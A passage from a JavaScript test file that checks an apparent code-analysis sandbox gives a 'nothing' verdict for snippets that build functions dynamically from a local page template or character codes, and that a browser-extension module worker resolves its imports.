  "a page template that it turns into a function": ["nothing", `const page = require("fs").readFileSync(__dirname + "/page.html", "utf8"); const body = "let out = " + JSON.stringify(page).replace(/\\{\\{(\\w+)\\}\\}/g, (_, n) => '" + data.' + n + ' + "') + "; return out;"; console.log("RESULT", new Function("data", body)({ title: "Hello" }));`, "page.html", new TextEncoder().encode(`<html><body class="welcome"><h1>{{title}}</h1><p>Several ordinary words stand here</p></body></html>`), /RESULT .*Hello/],
  "it reads a page and builds a function of its own": ["nothing", `const page = require("fs").readFileSync(__dirname + "/page.html", "utf8"); const same = [112, 105].map((c, i) => "path.charCodeAt(" + (i + 1) + ") === " + c).join(" && "); console.log("RESULT", new Function("path", "return " + same)("/pi"), page.length);`, "page.html", new TextEncoder().encode("<html></html>"), /RESULT true/],
};
for (const [name, [verdict, code, file, bytes, wanted]] of Object.entries(FROM_FILES)) test(`where code comes from: ${name}`, async () => {
  const got = await PACKAGE(code, "", [{ name: file, bytes }]);
  assert.equal(got.verdict, verdict, JSON.stringify(got.events) + got.error);
  if (wanted) assert.match(got.output, wanted);
});

test("a module worker finds its parts by an address from the root", async () => {
  const got = await look(browser({ "src/bg.js": `import { near } from "/libs/x.js"; import { far } from "./y.js"; console.log("RESULT", near + far);`, "libs/x.js": "export const near = 1;", "src/y.js": "export const far = 2;" }, { background: { service_worker: "src/bg.js", type: "module" } }));
  assert.match(got.output, /RESULT 3/, got.told);
});
